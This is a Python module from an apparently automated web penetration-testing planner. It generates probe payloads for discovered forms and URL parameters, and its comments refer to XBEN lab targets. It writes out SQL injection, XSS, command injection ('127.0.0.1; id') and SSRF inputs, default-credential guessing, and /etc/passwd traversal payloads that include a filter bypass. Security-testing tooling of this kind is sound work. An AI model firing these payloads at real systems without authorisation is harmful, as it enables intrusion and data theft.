"""Form/query payload variant generation for the adaptive planner.

Given a discovered form (or a URL's query parameters), these helpers produce a small,
deduplicated set of ``(rationale, payload)`` probes — reflection markers, default
credentials, SQLi/XSS/LFI/SSRF/command-injection reachability probes — scoped by the
instruction tags. Pure functions with no planner state, extracted from
``AdaptivePlannerSelfCorrection`` so the planner core stays focused on orchestration.
"""

from __future__ import annotations

import json
import re
from typing import Any, Iterable
from urllib.parse import parse_qsl, urlparse, unquote

from sage.core import instruction_credentials
from sage.core.sql_payloads import generate_boolean_pairs


_FOCUSED_VULN_TAGS = {"sqli", "xss", "ssti", "nosqli", "ssrf", "xxe", "rce", "misconfig", "idor"}
_SQLISH_PARAM_TOKENS = {
    "id", "q", "query", "search", "filter", "where", "sort", "order",
    "type", "category", "cat", "name", "title", "keyword", "email", "user", "account",
    "password", "pass", "pw",
}


def _param_tokens(param: str) -> set[str]:
    return {token for token in re.split(r"[^a-z0-9]+", str(param or "").lower()) if token}


def probe_compatible(tool: str, param: str, tags: set[str]) -> bool:
    """Return whether an active probe family fits the requested class and input shape.

    Explicit operator intent wins. For broad scans, parameter names provide a conservative
    routing hint so URL callbacks do not receive Mongo operators and numeric IDs do not
    receive every expensive probe family.
    """
    tool = str(tool or "")
    lowered = str(param or "").lower()
    focused = tags & _FOCUSED_VULN_TAGS
    tool_tags = {
        "differential_probe": {"sqli"},
        "oob_probe": {"ssrf", "xxe", "rce"},
        "misconfig_probe": {"misconfig"},
        "ssti_probe": {"ssti"},
        "nosqli_probe": {"nosqli"},
        "command_injection_probe": {"rce", "command_injection"},
    }.get(tool, set())
    if focused:
        return bool(focused & tool_tags)

    if tool == "differential_probe":
        return bool(_param_tokens(lowered) & _SQLISH_PARAM_TOKENS)
    if tool == "oob_probe":
        return any(token in lowered for token in ("url", "uri", "host", "domain", "ip", "callback", "webhook", "xml", "file", "cmd", "command", "ping", "service", "process", "exec", "shell"))
    if tool == "misconfig_probe":
        return any(token in lowered for token in ("url", "uri", "next", "redirect", "return", "callback", "host", "origin", "header"))
    if tool == "ssti_probe":
        return any(token in lowered for token in ("name", "template", "view", "render", "content", "message", "title"))
    if tool == "nosqli_probe":
        return any(token in lowered for token in ("user", "name", "filter", "query", "where", "search", "email", "account"))
    if tool == "command_injection_probe":
        # Nouns for a process or a thing to be acted on, which is what a shell wrapper takes.
        # `file`/`path` are deliberately absent: those are file-read sinks, and including them
        # spent command-injection budget on every upload field. A bare `name` is absent for
        # the same reason - it matches `username` and `filename` and routes almost everything
        # here.
        return any(
            token in lowered
            for token in (
                "cmd", "command", "exec", "run", "script", "shell", "process", "service",
                "daemon", "task", "job", "action", "target", "host", "ip", "ping",
            )
        )
    return True


def _looks_like_absolute_url(value: str) -> bool:
    parsed = urlparse(str(value or "").strip())
    return parsed.scheme.lower() in {"http", "https"} and bool(parsed.netloc)


def _looks_like_text_input(value: str) -> bool:
    text = str(value or "").strip()
    if not text or len(text) > 256 or _looks_like_absolute_url(text):
        return False
    return not text.isdecimal()


#: Any `sage`-prefixed token this tool sends into a target, whatever separator it uses. The
#: list form held only the underscore spellings - `sage_reflect`, `sage_diff`, `sage_marker` -
#: while the probes also emit hyphenated ones: `sage-open-redirect`, `sage-redirect-check`,
#: `sage-cors-check`, `sage-host-check`. A hyphenated payload therefore read as ordinary target
#: content, and the URL carrying it was followed like any other discovery. Measured on one lab:
#: the open-redirect probe appended `next=https://example.com/sage-open-redirect` to the login
#: path, that URL became an endpoint, the login form on it inherited the query, and 24 of the
#: run's 43 form submissions went to a URL carrying this tool's own payload while the real
#: profile page was never requested once.
#:
#: The lookbehind matters: "message", "passage" and "usage_report" all contain `sage`, and the
#: last of those would otherwise match and silently drop a legitimate endpoint.
_PROBE_MARKER_RE = re.compile(r"(?<![a-z0-9])sage[-_][a-z0-9][a-z0-9_-]{2,}")


def is_probe_marker(value: str) -> bool:
    """Whether a value is something this tool sent, rather than something the target holds.

    Percent-decoded first, because a marker reaches us inside a query string far more often
    than on its own.
    """
    raw = str(value or "")
    lowered = unquote(raw).lower()
    return bool(_PROBE_MARKER_RE.search(lowered)) or any(
        marker in lowered for marker in ("<sage-browser>", "{{payload}}")
    )


def probe_priority(tool: str, point: dict[str, Any], tags: set[str]) -> int:
    """Rank an injection point for a probe family without causing broad fan-out.

    A score greater than one is a concrete routing signal (explicit operator intent,
    parameter-name semantics, or a URL-shaped baseline). A score of one is a bounded
    exploratory fallback for opaque text inputs. The planner only uses that fallback when
    no concrete point exists for the family, and then schedules at most one.
    """
    param = str(point.get("param", "") or "")
    baseline = str(point.get("baseline_value", "") or "")
    focused = tags & _FOCUSED_VULN_TAGS

    if is_probe_marker(baseline):
        return 0
    if probe_compatible(tool, param, tags):
        return 100 if focused else 60
    if focused:
        return 0
    if tool == "differential_probe" and _looks_like_text_input(baseline):
        return 1
    if tool == "oob_probe" and _looks_like_absolute_url(baseline):
        return 55
    if tool == "misconfig_probe" and (
        _looks_like_absolute_url(baseline) or baseline.startswith(("/", "//"))
    ):
        return 45
    if tool in {"ssti_probe", "nosqli_probe", "command_injection_probe"} and _looks_like_text_input(baseline):
        return 1
    # `_looks_like_text_input` excludes an absolute URL, which is right for template and
    # operator injection - neither reaches a shell - and wrong for command injection, where an
    # endpoint handed a URL commonly passes it to curl or wget through one. Scoring it 0 meant
    # the family was never scheduled on the single input that reaches the shell, while the
    # name-matched oob and misconfig probes both took the same point at 55 and 45.
    #
    # The generic tier, so at most one step reaches it: this is a routing correction, not a
    # reason to spend more.
    if tool == "command_injection_probe" and _looks_like_absolute_url(baseline):
        return 1
    return 0


def field_names(form: dict[str, Any]) -> list[str]:
    return [str(field) for field in form.get("fields", []) if isinstance(field, str) and str(field).strip()]


_CREDENTIAL_FIELD_TOKENS = ("pass", "pwd", "secret")


def submission_method(form_method: str, fields: Iterable[str]) -> str:
    """How to submit this form. A credential form is POSTed whatever the markup leaves out.

    HTML defaults a method-less ``<form>`` to GET, and a script-driven login leaves it out
    precisely because the script supplies the method itself - XBEN-003's password form is a
    bare ``<form>`` whose submit handler ``fetch``es the same URL with ``method: 'POST'``.
    Taking the markup at its word puts the password in a query string, which the runner
    refuses as unsafe ("sensitive form field in GET blocked"), so the form is never submitted
    at all and nothing behind the login exists. Both facts point the same way: a form carrying
    a password is a POST.
    """
    method = str(form_method or "").strip().upper() or "GET"
    if method == "GET" and any(
        token in str(name).lower() for name in fields for token in _CREDENTIAL_FIELD_TOKENS
    ):
        return "POST"
    return method


def baseline_value_for_field(field: str) -> str:
    lowered = field.lower()
    if "pass" in lowered:
        return "admin"
    # The identifier test comes first because "user" is a substring of "user_id": with the
    # username test ahead of it, every `user_id`/`account_id` hidden field was filled with
    # "admin", which a backend that looks the value up rejects outright.
    if lowered in {"id", "uid", "idx", "no", "num", "page"} or lowered.endswith("_id"):
        return "1"
    if any(token in lowered for token in ("user", "login", "email", "account")):
        return "admin"
    if any(token in lowered for token in ("url", "uri", "next", "redirect", "return", "callback")):
        return "http://127.0.0.1/"
    if any(token in lowered for token in ("file", "path", "page", "template")):
        return "index"
    if any(token in lowered for token in ("host", "ip", "domain")):
        return "127.0.0.1"
    return "sage"


#: Credential pairs are cheap - one request each - and a wrong guess makes every
#: authenticated surface unreachable, so they get their own slots instead of competing with
#: the injection payloads for the same three. XBEN-001 is why: its password form yielded
#: admin/admin, user/user, guest/guest and test/test in that order, the shared cap kept the
#: first three, and `test`/`test` - the pair the lab actually seeds - was never tried.
_CREDENTIAL_VARIANT_LIMIT = 5
_PAYLOAD_VARIANT_LIMIT = 3


def bounded_form_variants(
    form: dict[str, Any],
    tags: set[str],
    instruction: str,
) -> list[tuple[str, dict[str, str]]]:
    """``form_payload_variants`` with credential and injection variants bounded separately."""
    credentials: list[tuple[str, dict[str, str]]] = []
    payloads: list[tuple[str, dict[str, str]]] = []
    for rationale, payload in form_payload_variants(form, tags=tags, instruction=instruction):
        bucket = credentials if "credential" in rationale.lower() else payloads
        bucket.append((rationale, payload))
    return credentials[:_CREDENTIAL_VARIANT_LIMIT] + payloads[:_PAYLOAD_VARIANT_LIMIT]


def form_payload_variants(
    form: dict[str, Any],
    tags: set[str],
    instruction: str,
) -> list[tuple[str, dict[str, str]]]:
    fields = field_names(form)
    if not fields:
        return []
    lowered_instruction = (instruction or "").lower()
    variants: list[tuple[str, dict[str, str]]] = []
    base = {field: baseline_value_for_field(field) for field in fields}
    low_fields = {field.lower(): field for field in fields}
    username_field = next(
        (field for field in fields if any(token in field.lower() for token in ("user", "login", "email", "account"))),
        "",
    )
    password_field = next((field for field in fields if "pass" in field.lower()), "")

    if any("pass" in field.lower() for field in fields) and any(
        token in " ".join(low_fields) for token in ("user", "login", "email", "account")
    ):
        if username_field and password_field:
            # Credentials the operator stated in the brief come first: they are supplied, not
            # guessed, and whether the authenticated surface is reached at all depends on
            # them. Each is tried as written and lowercased, because prose capitalises a name
            # while the account behind it usually is not capitalised.
            for username, password in instruction_credentials.extract_credentials(instruction):
                supplied = dict(base)
                supplied[username_field] = username
                supplied[password_field] = password
                variants.append((f"operator-supplied credential {username}", supplied))
        variants.append(("single default credential probe", dict(base)))
        if username_field and password_field:
            for username, password in (("user", "user"), ("guest", "guest"), ("test", "test")):
                credential_probe = dict(base)
                credential_probe[username_field] = username
                credential_probe[password_field] = password
                variants.append((f"default credential probe {username}/{password}", credential_probe))

    elif username_field:
        # A login split across two pages asks for the username alone, and answers an unknown
        # one by re-rendering the same page: without a real account name the second stage is
        # never revealed and nothing behind the login exists. `baseline_value_for_field` only
        # ever offered "admin", so XBEN-001 reached `/password/test` only when the LLM happened
        # to plan that submission; the four names below cost one request each.
        for account in ("admin", "user", "guest", "test"):
            account_probe = dict(base)
            account_probe[username_field] = account
            variants.append((f"default credential probe account {account}", account_probe))

    searchable = [field for field in fields if any(token in field.lower() for token in ("q", "query", "search", "keyword", "name", "title", "content", "comment", "msg"))]
    identifier = [field for field in fields if field.lower() in {"id", "uid", "idx", "no", "num"} or field.lower().endswith("_id")]
    fileish = [field for field in fields if any(token in field.lower() for token in ("file", "path", "page", "template", "view"))]
    urlish = [field for field in fields if any(token in field.lower() for token in ("url", "uri", "next", "redirect", "return", "callback", "host", "ip", "domain"))]
    commandish = [field for field in fields if any(token in field.lower() for token in ("cmd", "command", "host", "ip", "domain", "ping", "service", "process", "exec", "shell"))]

    if searchable:
        reflected = dict(base)
        reflected[searchable[0]] = "SAGE_REFLECT_7x7"
        variants.append(("reflection marker probe", reflected))
    if searchable or identifier or "sqli" in tags or "sql" in lowered_instruction:
        target_field = (identifier or searchable or fields)[0]
        payload = dict(base)
        payload[target_field] = "' OR '1'='1"
        variants.append(("SQL parser reachability probe", payload))
    if searchable or "xss" in tags:
        target_field = (searchable or fields)[0]
        payload = dict(base)
        payload[target_field] = "<svg/onload=alert(1)>"
        variants.append(("XSS reflection probe", payload))
    if fileish or "lfi" in lowered_instruction or "file" in lowered_instruction:
        target_field = (fileish or fields)[0]
        payload = dict(base)
        payload[target_field] = "../../../../etc/passwd"
        variants.append(("file read probe", payload))
    if urlish or "ssrf" in lowered_instruction or "redirect" in lowered_instruction:
        target_field = (urlish or fields)[0]
        payload = dict(base)
        payload[target_field] = "http://127.0.0.1:80/"
        variants.append(("SSRF/open-redirect probe", payload))
    if commandish or "command" in lowered_instruction or "rce" in lowered_instruction:
        target_field = (commandish or fields)[0]
        payload = dict(base)
        payload[target_field] = "127.0.0.1; id"
        variants.append(("command injection marker probe", payload))

    deduped: list[tuple[str, dict[str, str]]] = []
    seen: set[str] = set()
    for rationale, payload in variants:
        signature = json.dumps(payload, sort_keys=True, ensure_ascii=True)
        if signature in seen:
            continue
        seen.add(signature)
        deduped.append((rationale, payload))
    return deduped


def query_payload_variants(
    endpoint: str,
    tags: set[str],
    instruction: str,
) -> list[tuple[str, dict[str, str]]]:
    parsed = urlparse(endpoint)
    params = [key for key, _ in parse_qsl(parsed.query, keep_blank_values=True)]
    if not params:
        return []
    pseudo_form = {"fields": params}
    return form_payload_variants(pseudo_form, tags=tags, instruction=instruction)


def form_query_target(form: dict[str, Any]) -> tuple[str, str] | None:
    """Name the URL and field a GET form submits to, as (action, field).

    Submitting `<form action="/page"><input name="name">` lands on /page?name=..., so the
    action and the field together describe a query surface even when the crawler only ever saw
    /page without a query string. The dom_xss candidate builder keyed parameters off
    `urlparse(endpoint).query`, which is empty in that case, so XBEN-013's real sink was never
    tried while /xss?input= and /search?q= were guessed instead. Diagnosed 2026-10-14.

    Returns None for non-GET forms, for forms with no action, and for fields that
    ``browser_actions_for_form`` would also refuse (files, passwords, tokens).
    """
    if str(form.get("method", "GET") or "GET").upper() != "GET":
        return None
    action = str(form.get("action", "") or "").strip()
    if not action:
        return None
    file_fields = set(form.get("file_fields", []) or [])
    fields = [field for field in field_names(form) if field not in file_fields]
    safe = [
        field
        for field in fields
        if not any(token in field.lower() for token in ("pass", "token", "csrf", "secret", "file"))
    ]
    if not safe:
        return None
    return action, safe[0]


def browser_actions_for_form(form: dict[str, Any]) -> list[dict[str, str]]:
    """Build a structured payload+submit sequence for a discovered text-like form field."""
    file_fields = set(form.get("file_fields", []) or [])
    fields = [field for field in field_names(form) if field not in file_fields]
    if not fields:
        return []
    preferred = [
        field
        for field in fields
        if any(token in field.lower() for token in ("q", "query", "search", "keyword", "name", "title", "message", "comment"))
    ]
    safe_fallback = [
        field
        for field in fields
        if not any(token in field.lower() for token in ("pass", "token", "csrf", "secret", "file"))
    ]
    if not preferred and not safe_fallback:
        return []
    field = (preferred or safe_fallback)[0]
    escaped = field.replace("\\", "\\\\").replace('"', '\\"')
    selector = f'[name="{escaped}"]'
    return [
        {"action": "fill", "selector": selector, "value": "{{payload}}"},
        {"action": "press", "selector": selector, "key": "Enter"},
    ]


# Unique benign token used to detect input reflection in differential probes.
DIFF_MARKER = "SAGE_DIFF_MARK7"

# Path traversal reaching a file whose contents cannot be mistaken for anything else. The
# oracle is already in core.diff_scorer (`root:x:0:0:` present in the crafted response and
# absent from the baseline), so these only have to be sent.
#
# The second form exists because a single-pass filter is the common defence and the obvious
# payload loses to it. XBEN-079 and the clean set's XBEN-028 both run
# `str_replace(['../', './', '..\\', '.\\'], '', $id)` once: `../` is stripped outright, and
# the usual `....//` bypass is then finished off by the `./` rule. `....\/` survives instead -
# removing `..\` from it leaves `../` - which was verified against the live XBEN-079 container,
# where it returns /etc/passwd while every other form answers "Post not found".
#
# Reading /etc/passwd needs no knowledge of the application and no flag, which is the point:
# both labs' descriptions name a flag file, and guessing that name proves nothing either way.
_TRAVERSAL_PAYLOADS = (
    "../../../../etc/passwd",
    "....\\/....\\/....\\/....\\/etc/passwd",
)


# Parameter names worth spending two extra requests on a traversal attempt. The file-ish tokens
# are the obvious ones; the identifier names are here because `include($dir . $id)` is the
# common shape of the vulnerability - XBEN-079's sink is `id`, not a name containing "file".
# Deliberately not every parameter: tests/test_request_efficiency.py pins the SQL probe's
# payload list at two, and that cost guard is right.
_TRAVERSAL_PARAM_TOKENS = ("file", "path", "page", "template", "view", "doc", "include", "resource")
_TRAVERSAL_PARAM_NAMES = frozenset({"id", "post", "item", "name", "src"})


def is_traversal_candidate(param: str) -> bool:
    """Whether a parameter name is worth a path-traversal payload."""
    lowered = str(param or "").lower()
    if not lowered:
        return False
    return lowered in _TRAVERSAL_PARAM_NAMES or any(token in lowered for token in _TRAVERSAL_PARAM_TOKENS)


def differential_probe_params_at(
    url: str, param: str, location: str, baseline_value: str, method: str = "GET"
) -> dict[str, Any]:
    """Build ``differential_probe`` params for a specific injection point (any param, in the
    query or a POST/JSON body)."""
    base_value = baseline_value or "1"
    payloads = [f"{base_value}'", DIFF_MARKER]
    if is_traversal_candidate(param):
        payloads.extend(_TRAVERSAL_PAYLOADS)
    return {
        "method": method,
        "url": url,
        "param": param,
        "location": location,
        "baseline_value": base_value,
        "payloads": payloads,
        "boolean": {"true": f"{base_value} AND 1=1", "false": f"{base_value} AND 1=2"},
        "boolean_variants": [
            pair for pair in generate_boolean_pairs(base_value, limit=6) if pair.get("mode") == "paired"
        ][:5],
        "adaptive_sql": True,
        "max_sql_variants": 6,
        "marker": DIFF_MARKER,
    }


def injection_points(endpoints: list[str], observations: list[dict[str, Any]], *, max_points: int = 10) -> list[dict[str, Any]]:
    """Enumerate injectable input points from discovered endpoints and forms.

    Returns ``{url, param, location, method, baseline_value}`` for *every* query parameter of
    each endpoint plus *every* field of each discovered form (POST bodies use ``location=data``,
    JSON forms use ``location=json``). This is the recall multiplier: the deterministic probers
    target all these points, not just the first query parameter of one endpoint.
    """
    points: list[dict[str, Any]] = []
    seen: set[tuple[str, str, str]] = set()

    def add(url: str, param: str, location: str, method: str, baseline: str, form_fields: list[str] | None = None) -> None:
        param = str(param or "").strip()
        if not param or not url:
            return
        key = (url, param, location)
        if key in seen:
            return
        seen.add(key)
        point = {"url": url, "param": param, "location": location, "method": method, "baseline_value": baseline or "1"}
        if form_fields:
            point["form_fields"] = form_fields
        points.append(point)

    for endpoint in endpoints:
        parsed = urlparse(endpoint)
        endpoint_name = parsed.path.rsplit("/", 1)[-1].lower()
        if re.match(r"(?:soap|xml)(?:$|[._-])", endpoint_name) and "wsdl" not in endpoint_name:
            add(endpoint, "__xml_body__", "raw", "POST", "<r>sage</r>")
        if not parsed.query:
            continue
        for name, value in parse_qsl(parsed.query, keep_blank_values=True):
            # Keep the complete endpoint here. The runner replaces only the field under
            # test, preserving companion inputs (for example a required submit button or
            # category selector) that may be necessary for the server-side branch to run.
            add(endpoint, name, "query", "GET", value or baseline_value_for_field(name))

    for observation in observations:
        if str(observation.get("type", "")) != "form":
            continue
        try:
            form = json.loads(str(observation.get("value", "") or "{}"))
        except Exception:
            continue
        action = str(form.get("action", "") or "")
        method = str(form.get("method", "GET")).upper()
        enctype = str(form.get("enctype", "") or "").lower()
        location = "json" if "json" in enctype else ("data" if method != "GET" else "query")
        file_fields = set(form.get("file_fields", []) or [])
        fields = [
            field for field in (form.get("fields", []) or [])
            if isinstance(field, str) and field.strip() and field not in file_fields
        ]
        for field in fields:
            if isinstance(field, str) and field.strip():
                add(action, field, location, method, baseline_value_for_field(field), fields)

    return points[:max_points]
